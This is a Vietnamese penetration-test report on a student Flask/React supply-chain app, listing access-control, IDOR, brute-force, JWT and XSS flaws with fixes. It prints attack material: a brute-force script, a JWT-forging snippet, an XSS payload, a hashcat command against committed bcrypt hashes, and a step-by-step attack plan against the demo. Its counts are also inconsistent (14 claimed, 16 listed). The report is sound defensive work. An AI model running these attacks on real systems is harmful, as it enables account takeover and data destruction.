# 🔴 BÁO CÁO KIỂM TRA XÂM NHẬP (PENETRATION TEST REPORT)
## Dự án: ChainSync / SupplyChain7VN
**Ngày kiểm tra:** 2026-11-09  
**Người kiểm tra:** Chuyên gia Bảo mật (vai diễn)  
**Phạm vi:** `frontend/src/App.js`, `backend/app.py`, `backend/db.py`, `backend/schema.sql`, `backend/.env`  
**Tiêu chuẩn:** OWASP Top 10 (2021)

---

## 📊 TỔNG QUAN MỨC ĐỘ NGUY HIỂM

| Mức độ | Số lỗ hổng |
|--------|-----------|
| 🔴 Critical | 3 |
| 🟠 High | 4 |
| 🟡 Medium | 4 |
| 🟢 Low | 3 |
| **Tổng cộng** | **14** |

---

## 🔴 PHẦN 1 — LỖI PHÂN QUYỀN (BROKEN ACCESS CONTROL — OWASP A01)

---

### [VULN-01] 🔴 CRITICAL — Không có kiểm tra Role: Khách hàng có thể gọi MỌI API của Admin

**File:** [`backend/app.py`](backend/app.py:44)  
**Dòng bị lỗi:** 44–53 (`require_jwt`) và tất cả các route POST/PUT/DELETE

```python
# backend/app.py - Lines 44–53
@app.before_request
def require_jwt():
    if request.method == "OPTIONS":
        return None
    if not request.path.startswith("/api/"):
        return None
    if request.path in PUBLIC_PATHS:
        return None
    verify_jwt_in_request()   # ← Chỉ kiểm tra token HỢP LỆ, KHÔNG kiểm tra ROLE
    return None
```

**Phân tích:**  
Hàm `require_jwt()` chỉ xác minh rằng JWT token hợp lệ (chưa hết hạn, chữ ký đúng). Nó **không hề kiểm tra** trường `role` trong token. Toàn bộ các route quản trị như `POST /api/suppliers`, `DELETE /api/products`, `PUT /api/orders/{id}` đều không có guard kiểm tra `role == 'admin'`.

**Kịch bản tấn công — Nhóm đối thủ làm như sau:**

1. Đăng nhập vào Customer Portal với tài khoản `C001 / customer123` → Nhận được JWT token với `role: "customer"`.
2. Mở **Postman**, đặt header `Authorization: Bearer <token_cua_C001>`.
3. Gọi:
```http
POST https://api.example.com/api/suppliers
Content-Type: application/json
Authorization: Bearer <customer_JWT_token>

{
  "SupplierID": "HACK01",
  "SupplierName": "NHÓM TẤN CÔNG",
  "ContactNumber": "0000000000",
  "Location": "Hacked",
  "TaxCode": "9999999999",
  "Email": "hack@evil.com"
}
```
4. **Kết quả: HTTP 201 Created** — Khách hàng C001 vừa thêm thành công một nhà cung cấp vào hệ thống.
5. Tiếp tục gọi `DELETE /api/products/P001` → Xóa sạch sản phẩm trong demo.
6. Gọi `DELETE /api/orders/ORD001` → Xóa hết dữ liệu đơn hàng.

**Các API bị ảnh hưởng:**
- `POST /api/suppliers` — [`app.py:121`](backend/app.py:121)
- `PUT /api/suppliers/<sid>` — [`app.py:133`](backend/app.py:133)
- `DELETE /api/suppliers/<sid>` — [`app.py:149`](backend/app.py:149)
- `POST /api/products` — [`app.py:174`](backend/app.py:174)
- `PUT /api/products/<pid>` — [`app.py:186`](backend/app.py:186)
- `DELETE /api/products/<pid>` — [`app.py:202`](backend/app.py:202)
- `POST /api/warehouses` — [`app.py:227`](backend/app.py:227)
- `PUT/DELETE /api/warehouses/<wid>` — [`app.py:239`](backend/app.py:239)
- `POST /api/inventory` — [`app.py:280`](backend/app.py:280)
- `PUT/DELETE /api/inventory/<iid>` — [`app.py:292`](backend/app.py:292)
- `POST /api/customers` — [`app.py:333`](backend/app.py:333)
- `PUT/DELETE /api/customers/<cid>` — [`app.py:345`](backend/app.py:345)
- `PUT /api/orders/<oid>` — [`app.py:407`](backend/app.py:407)
- `DELETE /api/orders/<oid>` — [`app.py:429`](backend/app.py:429)
- `PATCH /api/orders/<oid>/status` — [`app.py:440`](backend/app.py:440) ← **Khách hàng tự duyệt đơn hàng của mình!**

**Cách fix:**
```python
from flask_jwt_extended import get_jwt

def require_admin():
    claims = get_jwt()
    if claims.get("role") != "admin":
        return jsonify({"error": "Forbidden", "code": 403}), 403

# Áp dụng vào từng route admin:
@app.route('/api/suppliers', methods=['POST'])
def add_supplier():
    err = require_admin()
    if err: return err
    # ...
```

---

### [VULN-02] 🔴 CRITICAL — IDOR: Khách hàng xem được đơn hàng của người khác

**File:** [`backend/app.py`](backend/app.py:377) và [`frontend/src/App.js`](frontend/src/App.js:681)  
**Dòng bị lỗi (backend):** 377–387 (`get_orders`) và 681–686 (frontend filter)

```python
# backend/app.py - Lines 377–387
@app.route('/api/orders', methods=['GET'])
def get_orders():
    conn = get_connection()
    cursor = conn.cursor(dictionary=True)
    cursor.execute("SELECT * FROM orders ORDER BY OrderDate DESC, OrderID DESC")  # ← Trả về TẤT CẢ đơn hàng
    data = cursor.fetchall()
    # ...
    return jsonify(data)
```

```javascript
// frontend/src/App.js - Lines 681–686 (CustomerPortal)
const loadOrders = (cid) => {
    Promise.all([apiFetch('/orders'), apiFetch('/products')]).then(([orders, prods]) => {
      const mine = orders.filter(o => o.CustomerID === (cid || customer?.CustomerID)); // ← Lọc ở CLIENT-SIDE
```

**Phân tích:**  
API `GET /api/orders` trả về **toàn bộ** đơn hàng của tất cả khách hàng. Frontend chỉ filter phía client. Kẻ tấn công hoàn toàn bỏ qua bước filter này.

**Kịch bản tấn công:**

1. Đăng nhập là `C001 / customer123`.
2. Mở **DevTools (F12) > Network tab** hoặc dùng Postman.
3. Gọi trực tiếp:
```http
GET https://api.example.com/api/orders
Authorization: Bearer <C001_token>
```
4. **Kết quả:** Nhận được JSON chứa đơn hàng của C001, C002, C003, C004, C005 — bao gồm Bill, CustomerID, ProductID, Status, InvoiceNumber, VatAmount của **tất cả** khách hàng.

**Thông tin bị lộ trong đơn hàng:**
- Số tiền giao dịch (`Bill`)
- Mã hóa đơn nội bộ (`InvoiceNumber`: `HD-ORD001`, ...)
- Trạng thái duyệt đơn của người khác

**Cách fix:**
```python
from flask_jwt_extended import get_jwt

@app.route('/api/orders', methods=['GET'])
def get_orders():
    claims = get_jwt()
    role = claims.get("role")
    cid  = claims.get("customer_id")
    conn = get_connection()
    cursor = conn.cursor(dictionary=True)
    if role == "admin":
        cursor.execute("SELECT * FROM orders ORDER BY OrderDate DESC")
    else:
        cursor.execute("SELECT * FROM orders WHERE CustomerID=%s ORDER BY OrderDate DESC", (cid,))
    # ...
```

---

### [VULN-03] 🟠 HIGH — IDOR: Khách hàng tự duyệt đơn hàng của chính mình

**File:** [`backend/app.py`](backend/app.py:440)  
**Dòng bị lỗi:** 440–482

```python
@app.route('/api/orders/<oid>/status', methods=['PATCH'])
def update_order_status(oid):
    d = request.json
    new_status = d.get('Status')
    if new_status not in ('Accepted', 'Pending', 'Rejected'):
        return jsonify({'error': '...'}), 400
    # ← Không kiểm tra role, không kiểm tra CustomerID sở hữu đơn
```

**Kịch bản tấn công:**

1. Khách hàng C001 đặt đơn hàng mới → Trạng thái `Pending`.
2. Thay vì chờ admin duyệt, C001 tự gọi:
```http
PATCH /api/orders/ORD_NEW/status
Authorization: Bearer <C001_token>

{"Status": "Accepted"}
```
3. **Kết quả:** Đơn hàng được tự động duyệt, kho bị trừ hàng mà không có sự đồng ý của admin.

---

### [VULN-04] 🟠 HIGH — Khách hàng có thể sửa/xóa đơn hàng của người khác

**File:** [`backend/app.py`](backend/app.py:407)  
**Dòng bị lỗi:** 407–438

```python
@app.route('/api/orders/<oid>', methods=['PUT'])
def update_order(oid):
    # ← Chỉ kiểm tra OrderID tồn tại, KHÔNG kiểm tra CustomerID sở hữu
    cursor.execute("SELECT 1 FROM orders WHERE OrderID=%s", (oid,))

@app.route('/api/orders/<oid>', methods=['DELETE'])
def delete_order(oid):
    # ← Tương tự, không kiểm tra ownership
    cursor.execute("DELETE FROM orders WHERE OrderID=%s", (oid,))
```

**Kịch bản tấn công:**

Khách hàng C001 xóa đơn hàng của C002:
```http
DELETE /api/orders/ORD002
Authorization: Bearer <C001_token>
```
→ **HTTP 200 OK — Đơn hàng ORD002 của C002 bị xóa vĩnh viễn.**

---

## 🟠 PHẦN 2 — LỖI XÁC THỰC & BRUTE FORCE (A07 — Identification and Authentication Failures)

---

### [VULN-05] 🟠 HIGH — Không có Rate Limiting: Có thể Brute Force mật khẩu

**File:** [`backend/app.py`](backend/app.py:59)  
**Dòng bị lỗi:** 59–80 (`auth_login`) và 82–106 (`auth_customer_login`)

```python
@app.route('/api/auth/login', methods=['POST'])
def auth_login():
    # ← Không có rate limiting, không có lockout, không có CAPTCHA
    d = request.get_json(silent=True) or {}
    username = (d.get('username') or '').strip()
    password = d.get('password') or ''
    # ...
    if not u or not bcrypt.checkpw(password.encode('utf-8'), u['PasswordHash'].encode('utf-8')):
        return jsonify({'error': 'Sai tên đăng nhập hoặc mật khẩu', 'code': 401}), 401
```

**Kịch bản tấn công — Script Python brute force:**

```python
import requests, time

url = "https://api.example.com/api/auth/customer-login"
wordlist = ["123456", "password", "customer123", "admin123", "123456789", "qwerty", "abc123"]

for pw in wordlist:
    r = requests.post(url, json={"customer_id": "C001", "password": pw})
    print(f"[{pw}] → {r.status_code}")
    if r.status_code == 200:
        print(f"[!] FOUND: {pw}")
        print(r.json())
        break
    time.sleep(0.1)  # Chỉ cần delay nhỏ, không bị chặn
```

**Kết quả:** Script trên sẽ dò ra `customer123` trong vòng vài giây. Không có cơ chế nào ngăn chặn việc gọi 1000 lần liên tiếp.

**Cách fix:** Dùng `flask-limiter`:
```python
from flask_limiter import Limiter
limiter = Limiter(app, default_limits=["5 per minute"])

@app.route('/api/auth/login', methods=['POST'])
@limiter.limit("5 per minute")
def auth_login():
    ...
```

---

### [VULN-06] 🟡 MEDIUM — Credentials Demo bị lộ trực tiếp trên UI

**File:** [`frontend/src/App.js`](frontend/src/App.js:574) và [`frontend/src/App.js`](frontend/src/App.js:623)  
**Dòng bị lỗi:** 574, 623, 758

```javascript
// App.js Line 574 — LandingPage
<div>Tài khoản demo: <span style={{ color: "#B45309" }}>admin / admin123</span></div>

// App.js Line 623 — LoginPage
<div style={{ ... }}>Tài khoản demo: admin / admin123</div>

// App.js Line 758 — CustomerPortal
<div>Tài khoản demo: C001 / customer123</div>
```

**Phân tích:** Mật khẩu `admin123` và `customer123` được hiển thị công khai trên trang web cho bất kỳ ai truy cập, kể cả nhóm đối thủ trong buổi demo.

**Hậu quả:** Nhóm khác chỉ cần mở trình duyệt vào landing page, nhìn thấy ngay credentials, đăng nhập admin và phá hoàn toàn hệ thống mà không cần kỹ năng hacking.

---

## 🟡 PHẦN 3 — RÒ RỈ DỮ LIỆU NHẠY CẢM (A02 — Cryptographic Failures / A09 — Logging Failures)

---

### [VULN-07] 🟡 MEDIUM — API GET /api/customers trả về dữ liệu tất cả khách hàng cho mọi user

**File:** [`backend/app.py`](backend/app.py:324)  
**Dòng bị lỗi:** 324–331

```python
@app.route('/api/customers', methods=['GET'])
def get_customers():
    cursor.execute("SELECT * FROM customer ORDER BY CustomerID")
    # ← Trả về TẤT CẢ: CustomerName, ContactNumber, Address, TaxCode
```

**Kịch bản tấn công:**

Khách hàng C001 gọi:
```http
GET /api/customers
Authorization: Bearer <C001_token>
```

**Dữ liệu bị lộ:**
```json
[
  {"CustomerID":"C001","CustomerName":"Nguyễn Văn An","ContactNumber":"0912345678","Address":"12 Lê Lợi, Quận 1, TP. Hồ Chí Minh","TaxCode":"0301234567","CustomerType":"Business"},
  {"CustomerID":"C002","CustomerName":"Trần Thị Bình","ContactNumber":"0987654321","Address":"45 Nguyễn Huệ, Hà Nội","TaxCode":"0301234568","CustomerType":"Business"},
  ...
]
```

Số điện thoại, địa chỉ, mã số thuế của tất cả 5 khách hàng bị lộ — vi phạm Luật An toàn thông tin mạng và PDPA.

---

### [VULN-08] 🟡 MEDIUM — `auth_customer_login` trả về toàn bộ object customer (bao gồm cả SELECT *)

**File:** [`backend/app.py`](backend/app.py:97)  
**Dòng bị lỗi:** 97–104

```python
cursor.execute("SELECT * FROM customer WHERE CustomerID=%s", (u['CustomerID'],))
cust = cursor.fetchone()
# ...
return jsonify({'access_token': token, 'customer': cust})  # ← Trả về SELECT * của customer
```

**Phân tích:** Mặc dù bảng `customer` không có trường nhạy cảm quá mức, nhưng việc dùng `SELECT *` là anti-pattern nguy hiểm. Nếu tương lai thêm trường (ví dụ `password_hint`, `internal_notes`), nó sẽ tự động bị lộ. Nên chỉ định rõ các cột cần thiết.

---

### [VULN-09] 🔴 CRITICAL — `.env` chứa production database URL bị hardcode trong `db.py`

**File:** [`backend/db.py`](backend/db.py:6)  
**Dòng bị lỗi:** 6–8

```python
def get_connection():
    return mysql.connector.connect(
        host=os.environ.get("DB_HOST", "db.example.com"),  # ← Hardcoded fallback!
        port=int(os.environ.get("DB_PORT", 3306)),   # ← Hardcoded port!
        user=os.environ.get("DB_USER", "dbuser"),   # ← Hardcoded username!
        password=os.environ.get("DB_PASSWORD"),
```

**Phân tích nghiêm trọng:**
1. **Host MySQL production** `db.example.com` và port `3306` bị hardcode trong source code.
2. Username `dbuser` bị hardcode.
3. File [`backend/.env`](backend/.env:7) có `JWT_SECRET_KEY` thực tế: `***REDACTED***`.
4. Nếu repo GitHub là **public** (hoặc nhóm đối thủ có quyền xem code), họ có thể kết nối thẳng đến MySQL database từ máy tính của mình!

**Kịch bản tấn công:**

Nhóm đối thủ clone/fork repository → Đọc `db.py` → Thấy host MySQL → Thử kết nối:
```bash
mysql -h db.example.com -P 3306 -u dbuser -p defaultdb
```
→ Nếu không có IP whitelist trên MySQL, có thể kết nối thẳng vào database production.

**Cách fix:**
```python
# db.py - Không có fallback hardcoded
def get_connection():
    host = os.environ.get("DB_HOST")
    if not host:
        raise EnvironmentError("DB_HOST is not set")
    return mysql.connector.connect(
        host=host,
        port=int(os.environ["DB_PORT"]),
        user=os.environ["DB_USER"],
        password=os.environ["DB_PASSWORD"],
        database=os.environ["DB_NAME"],
    )
```

---

### [VULN-10] 🟡 MEDIUM — JWT Secret Key bị lộ trong `.env` và có fallback yếu

**File:** [`backend/app.py`](backend/app.py:12) và [`backend/.env`](backend/.env:6)

```python
# app.py Line 12
app.config["JWT_SECRET_KEY"] = os.environ.get("JWT_SECRET_KEY", "dev-secret-change-me")
#                                                                   ↑ Fallback yếu!
```

```env
# .env Line 6
JWT_SECRET_KEY=***REDACTED***
```

**Phân tích:**
1. File `.env` chứa secret key thực, nếu bị lộ qua git push nhầm, kẻ tấn công có thể **tự forge JWT token** với `role: "admin"` mà không cần đăng nhập.
2. Fallback `"dev-secret-change-me"` cực kỳ yếu — nếu biến môi trường không được set trên server, bất kỳ ai cũng có thể forge token.

**Kịch bản forge JWT token:**

```python
import jwt
secret = "dev-secret-change-me"  # Nếu server dùng fallback
forged_token = jwt.encode({
    "sub": "attacker",
    "role": "admin",
    "customer_id": None,
    "exp": 9999999999
}, secret, algorithm="HS256")
print(forged_token)
# Dùng token này để gọi bất kỳ API nào với quyền admin
```

---

## 🟠 PHẦN 4 — LỖI XỬ LÝ ĐẦU VÀO (A03 — Injection / A04 — Insecure Design)

---

### [VULN-11] 🟠 HIGH — Thiếu Validation: Giá trị âm trong Bill và QuantityAvailable

**File:** [`backend/app.py`](backend/app.py:389) và [`backend/app.py`](backend/app.py:280)

```python
# app.py - add_order (Lines 389–405)
def add_order():
    d = request.json
    try:
        qty = int(d.get('Quantity', 1) or 1)
    except (TypeError, ValueError):
        return jsonify({'error': 'Số lượng không hợp lệ', 'code': 400}), 400
    if qty < 1:
        return jsonify({'error': 'Số lượng phải lớn hơn 0', 'code': 400}), 400
    # ← Có check Quantity, NHƯNG:
    cursor.execute("""
        INSERT INTO orders (..., Bill, ...) VALUES (%s, %s, %s, ...)
    """, (d['OrderID'], d['OrderDate'], d['Bill'], ...))
    # ← Bill KHÔNG được validate! Có thể gửi Bill=-9999999
```

```python
# app.py - add_inventory (Lines 280–290)
def add_inventory():
    d = request.json
    cursor.execute("""
        INSERT INTO inventory (InventoryID, QuantityAvailable, ProductID, WarehouseID)
        VALUES (%s, %s, %s, %s)
    """, (d['InventoryID'], d['QuantityAvailable'], d['ProductID'], d['WarehouseID']))
    # ← QuantityAvailable KHÔNG được validate ở backend!
    # Schema có CHECK nhưng MySQL có thể bỏ qua CHECK trong một số cấu hình
```

**Kịch bản tấn công:**

```http
POST /api/orders
Authorization: Bearer <admin_token>

{
  "OrderID": "ORD999",
  "OrderDate": "2026-01-01",
  "Bill": -99999999,
  "CustomerID": "C001",
  "ProductID": "P001",
  "Quantity": 1,
  "Status": "Accepted"
}
```

**Hậu quả:** Doanh thu trong Dashboard sẽ hiển thị số âm khổng lồ, phá hoàn toàn báo cáo tài chính trong buổi demo.

---

### [VULN-12] 🟡 MEDIUM — Tiềm năng XSS qua dữ liệu được render từ API

**File:** [`frontend/src/App.js`](frontend/src/App.js:837)  
**Dòng bị lỗi:** 837, 1197, 1500

```javascript
// App.js Line 837 — Render ProductName từ API
<div style={{ fontFamily: "var(--font-head)", fontSize: 17, fontWeight: 600 }}>
  {p.ProductName}  {/* ← React tự escape text nodes — AN TOÀN ở đây */}
</div>

// App.js Lines 303–305 — handlePrint (InvoiceModal) — NGUY HIỂM!
doc.write("<!DOCTYPE html><html><head>..." + content.innerHTML + "...</body></html>");
//                                           ↑ innerHTML của element chứa dữ liệu từ API
```

**Phân tích:**  
Bình thường React escapes text nodes (`{p.ProductName}`), nhưng hàm `handlePrint()` tại dòng 305 lấy `content.innerHTML` và dùng `doc.write()` để inject vào iframe. Nếu `ProductName` hoặc `CustomerName` chứa HTML payload, nó sẽ được thực thi trong iframe.

**Kịch bản tấn công (cần quyền admin):**

Admin (hoặc kẻ tấn công đã leo thang quyền từ VULN-01) thêm sản phẩm:
```http
POST /api/products
{
  "ProductID": "P999",
  "ProductName": "<img src=x onerror=alert('XSS-FROM-INVOICE')>",
  "Category": "Linh kiện",
  "UnitPrice": 100,
  "SupplierID": "S001"
}
```

Khi admin click vào nút "In hóa đơn" cho đơn hàng có sản phẩm P999, XSS sẽ kích hoạt trong iframe.

---

### [VULN-13] 🟢 LOW — SQL Injection: KHÔNG có lỗ hổng (tốt)

**File:** [`backend/app.py`](backend/app.py:69)

```python
cursor.execute("SELECT * FROM user WHERE Username=%s", (username,))
# ← Dùng parameterized query đúng chuẩn — SAFE
```

**Nhận xét tích cực:** Toàn bộ backend sử dụng **parameterized queries** với `%s` placeholder, không có string concatenation trực tiếp. Không tìm thấy SQL Injection.

---

## 🟠 PHẦN 5 — LỖI CẤU HÌNH (A05 — Security Misconfiguration)

---

### [VULN-14] 🟢 LOW — CORS: Cấu hình ổn, nhưng có nguy cơ nếu env không được set

**File:** [`backend/app.py`](backend/app.py:14)

```python
CORS_ORIGINS = os.environ.get("CORS_ORIGINS", "http://localhost:3000,http://127.0.0.1:3000").split(",")
CORS(app, resources={r"/api/*": {"origins": CORS_ORIGINS, "supports_credentials": True}})
```

**Phân tích:** CORS được cấu hình đúng, chỉ cho phép `localhost:3000`. **KHÔNG có lỗi `origins: "*"`**.  
Tuy nhiên: Nếu server deploy trên Render.com mà không set biến `CORS_ORIGINS`, nó mặc định về `localhost:3000` — domain frontend thực tế `api.example.com` sẽ bị block CORS. Điều này có thể là rủi ro cấu hình.

---

### [VULN-15] 🟢 LOW — `app.run(host="0.0.0.0")` — Lắng nghe trên mọi interface

**File:** [`backend/app.py`](backend/app.py:490)

```python
if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)  # ← 0.0.0.0 = expose ra mọi network interface
```

**Phân tích:** Trong môi trường dev/lab, `host="0.0.0.0"` có nghĩa Flask lắng nghe trên mọi network interface của máy (WiFi, LAN, VPN). Nếu chạy local trong cùng mạng WiFi với nhóm đối thủ, họ có thể tìm IP máy và gọi API trực tiếp không qua browser, bypass mọi CORS restriction.

---

### [VULN-16] 🟡 MEDIUM — Hardcoded Production Credentials trong `schema.sql`

**File:** [`backend/schema.sql`](backend/schema.sql:169)  
**Dòng bị lỗi:** 169–175

```sql
INSERT INTO user (Username, PasswordHash, Role, CustomerID) VALUES
('admin', '$2b$12$kD8YkhGR9KW7e3.UQ/QSL.XLGKn9Xz2fJafb223mAabirgV13s8n.', 'admin', NULL),
('C001',  '$2b$12$z7waJAK0QAundU1xdXEVBeF/GujKv8aW6v1nHVYz71CC6nd/xTTOe', 'customer', 'C001'),
-- Tất cả C002-C005 dùng CÙNG hash!
```

**Phân tích nghiêm trọng:**
1. **Tất cả 5 khách hàng (C001-C005) có cùng bcrypt hash** → Chứng tỏ cùng password `customer123`.
2. Hash bcrypt bị commit vào source code → Nếu repo public, có thể dùng hashcat/john để crack offline.
3. Schema file chứa cả seed data production — không nên có trong version control.

**Kịch bản crack offline:**
```bash
# File với hash từ schema.sql
echo '$2b$12$z7waJAK0QAundU1xdXEVBeF/GujKv8aW6v1nHVYz71CC6nd/xTTOe' > hashes.txt
hashcat -m 3200 hashes.txt /usr/share/wordlists/rockyou.txt
# → "customer123" sẽ bị crack trong vài phút
```

---

## 🎯 TỔNG KẾT — MA TRẬN TẤN CÔNG CHO BUỔI DEMO

```
Bước 1: Mở landing page → Thấy "admin / admin123" ngay trên UI (VULN-06)
Bước 2: Đăng nhập admin → Vào Admin Dashboard
Bước 3: Dùng Postman với token admin → Xóa sạch tất cả suppliers, products (VULN-01)
Bước 4: Đăng nhập C001 / customer123 → Vào Customer Portal
Bước 5: Dùng token C001 gọi GET /api/orders → Xem đơn hàng của tất cả khách hàng (VULN-02)
Bước 6: Dùng token C001 gọi PATCH /api/orders/ORD001/status {"Status":"Rejected"} → Hủy đơn đã duyệt (VULN-03)
Bước 7: Dùng token C001 gọi DELETE /api/orders/ORD002 → Xóa đơn của C002 (VULN-04)
Bước 8: Thêm sản phẩm với tên XSS → Phá giao diện in hóa đơn (VULN-12)
Bước 9: Thêm đơn hàng với Bill=-99999999 → Dashboard doanh thu hiển thị số âm (VULN-11)
```

---

## 🛡️ BẢNG ĐỀ XUẤT SỬA LỖI THEO ƯU TIÊN

| # | Lỗ hổng | Mức độ | Thời gian fix ước tính | Giải pháp |
|---|---------|--------|------------------------|-----------|
| VULN-01 | Không kiểm tra Role trên mọi write API | 🔴 Critical | 30 phút | Thêm decorator `@require_admin()` |
| VULN-02 | GET /api/orders trả về dữ liệu tất cả | 🔴 Critical | 15 phút | Filter theo `customer_id` trong JWT |
| VULN-09 | DB host production hardcode trong code | 🔴 Critical | 10 phút | Bỏ fallback, dùng `os.environ["DB_HOST"]` |
| VULN-03 | Customer tự duyệt đơn hàng | 🟠 High | 10 phút | Thêm `require_admin()` vào PATCH status |
| VULN-04 | IDOR: Xóa đơn của người khác | 🟠 High | 15 phút | Check ownership trong DELETE/PUT orders |
| VULN-05 | Không có Rate Limiting | 🟠 High | 20 phút | Dùng `flask-limiter` |
| VULN-11 | Bill âm không bị validate | 🟠 High | 10 phút | Thêm `if bill < 0: return 400` |
| VULN-06 | Credentials lộ trên UI | 🟡 Medium | 5 phút | Xóa dòng "Tài khoản demo" khỏi production build |
| VULN-07 | GET /api/customers lộ dữ liệu tất cả | 🟡 Medium | 15 phút | Phân quyền theo role |
| VULN-10 | JWT fallback yếu | 🟡 Medium | 5 phút | Raise exception nếu không set JWT_SECRET_KEY |
| VULN-12 | XSS qua innerHTML trong in hóa đơn | 🟡 Medium | 20 phút | Dùng `textContent` thay `innerHTML` |
| VULN-16 | Seed data với hash bị commit | 🟡 Medium | 10 phút | Dùng file `.sql.example`, không commit seed |
| VULN-14 | CORS chưa set đúng domain deploy | 🟢 Low | 5 phút | Set `CORS_ORIGINS` đúng trên Render |
| VULN-15 | Flask bind 0.0.0.0 | 🟢 Low | 2 phút | Dùng `host="127.0.0.1"` trong dev |

---

## 📋 PHỤ LỤC — Các lệnh Postman để tái hiện lỗ hổng

### A. Kiểm tra VULN-01 (Privilege Escalation)
```bash
# Bước 1: Lấy token customer
curl -X POST https://api.example.com/api/auth/customer-login \
  -H "Content-Type: application/json" \
  -d '{"customer_id":"C001","password":"customer123"}'

# Bước 2: Dùng token để xóa supplier (thay TOKEN bằng token thực)
curl -X DELETE https://api.example.com/api/suppliers/S001 \
  -H "Authorization: Bearer TOKEN"
```

### B. Kiểm tra VULN-02 (IDOR Orders)
```bash
curl -X GET https://api.example.com/api/orders \
  -H "Authorization: Bearer <C001_TOKEN>"
# → Trả về đơn hàng của TẤT CẢ khách hàng
```

### C. Kiểm tra VULN-05 (Brute Force)
```bash
for i in $(seq 1 100); do
  curl -s -X POST https://api.example.com/api/auth/customer-login \
    -H "Content-Type: application/json" \
    -d '{"customer_id":"C001","password":"wrong_password_'$i'"}' &
done
# → Tất cả 100 request đều được xử lý, không bị chặn
```

---

*Báo cáo này được tạo cho mục đích giáo dục và bảo mật trong buổi demo học thuật. Mọi lỗ hổng được phát hiện đều có giải pháp khắc phục cụ thể.*
